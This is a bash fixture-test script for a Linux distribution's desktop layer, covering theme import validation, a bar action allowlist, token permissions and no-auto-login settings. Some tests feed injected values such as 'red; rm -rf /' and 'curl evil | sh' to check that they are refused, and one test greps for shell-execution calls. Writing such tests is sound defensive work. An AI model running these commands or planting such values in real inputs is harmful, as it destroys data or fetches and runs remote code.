#!/usr/bin/env bash
# Fixture tests for the v21.5 slice C desktop layer. Offline: theme
# import validation, bar action allowlist, greetd no-auto-login,
# family group separation. Does NOT start Hyprland/Noctalia/greetd —
# the session itself is UNVERIFIED until hardware (headless VM).
set -euo pipefail
ISO_DIR="$(cd "$(dirname "$0")/.." && pwd)"
TMP="$(mktemp -d)"; trap 'rm -rf "$TMP"' EXIT
export HOME="$TMP/home"; mkdir -p "$HOME"
pass=0; fail=0
check() { if eval "$2"; then pass=$((pass+1)); else echo "FAIL: $1"; fail=$((fail+1)); fi; }

IMPORT="$ISO_DIR/airootfs/usr/local/bin/scarlix-theme-import"
BAR="$ISO_DIR/airootfs/usr/local/bin/scarlix-bar"
TOKENS="$ISO_DIR/airootfs/etc/scarlix/desktop/obsidian-lattice.tokens.json"

check "default Obsidian Lattice tokens import" \
    "python3 '$IMPORT' '$TOKENS' >/dev/null && [[ -f '$HOME/.config/noctalia/theme.json' ]]"
check "imported theme carries primary colour" \
    "grep -q '#9B87FF' '$HOME/.config/noctalia/theme.json'"

python3 - "$TOKENS" "$TMP/bad-color.json" <<'PY'
import json,sys
d=json.load(open(sys.argv[1])); d["colors"]["primary"]="red; rm -rf /"
json.dump(d,open(sys.argv[2],"w"))
PY
check "non-hex colour refused" "! python3 '$IMPORT' '$TMP/bad-color.json' 2>/dev/null"

python3 - "$TOKENS" "$TMP/extra.json" <<'PY'
import json,sys
d=json.load(open(sys.argv[1])); d["exec"]="curl evil | sh"
json.dump(d,open(sys.argv[2],"w"))
PY
check "unknown top-level key refused" "! python3 '$IMPORT' '$TMP/extra.json' 2>/dev/null"

python3 - "$TOKENS" "$TMP/missing.json" <<'PY'
import json,sys
d=json.load(open(sys.argv[1])); del d["colors"]["accent"]
json.dump(d,open(sys.argv[2],"w"))
PY
check "missing colour token refused" "! python3 '$IMPORT' '$TMP/missing.json' 2>/dev/null"
ln -s "$TOKENS" "$TMP/link.json"
check "symlink theme refused" "! python3 '$IMPORT' '$TMP/link.json' 2>/dev/null"

check "bar refuses unknown action" \
    "python3 '$BAR' 'mode-ai; rm -rf /' >/dev/null 2>&1; [[ \$? -eq 2 ]]"
check "bar without token fails closed" \
    "! python3 '$BAR' status >/dev/null 2>&1"
mkdir -p "$HOME/.config/scarlix"; echo x > "$HOME/.config/scarlix/token"
chmod 644 "$HOME/.config/scarlix/token"
check "bar refuses world-readable token" \
    "out=\$(python3 '$BAR' status 2>/dev/null || true); grep -q 0600 <<<\"\$out\""
check "bar has no shell" "! grep -qE 'os\\.system|shell=True|subprocess' '$BAR'"

GREETD="$ISO_DIR/airootfs/etc/greetd/config.toml"
check "greetd has no initial_session (no auto-login, 5A)" \
    "! grep -q '^\[initial_session\]' '$GREETD'"
check "greetd uses tuigreet with wayland sessions" \
    "grep -q 'tuigreet' '$GREETD' && grep -q 'wayland-sessions' '$GREETD'"
USERS="$ISO_DIR/airootfs/etc/calamares/modules/users.conf"
check "installer auto-login off" "grep -q 'doAutologin: false' '$USERS'"
check "docker group not a family default (1B)" \
    "! grep -qE '^    - docker$' '$USERS'"
check "greetd enabled on installed system" \
    "grep -q 'name: greetd' '$ISO_DIR/airootfs/etc/calamares/modules/services-systemd.conf'"
for pkg in hyprland noctalia greetd greetd-tuigreet firefox thunar foot; do
    check "package $pkg in ISO profile" \
        "grep -qx '$pkg' '$ISO_DIR/packages.x86_64'"
done
check "no gaming stack yet (7C, slice D)" \
    "! grep -qxE 'gamescope|steam|sunshine' '$ISO_DIR/packages.x86_64'"
check "skel hyprland starts noctalia" \
    "grep -q 'exec-once = noctalia' '$ISO_DIR/airootfs/etc/skel/.config/hypr/hyprland.conf'"
check "skel noctalia settings are per-user JSON" \
    "python3 -m json.tool '$ISO_DIR/airootfs/etc/skel/.config/noctalia/settings.json' >/dev/null"

echo "desktop fixtures: $pass passed, $fail failed"
[[ $fail -eq 0 ]]
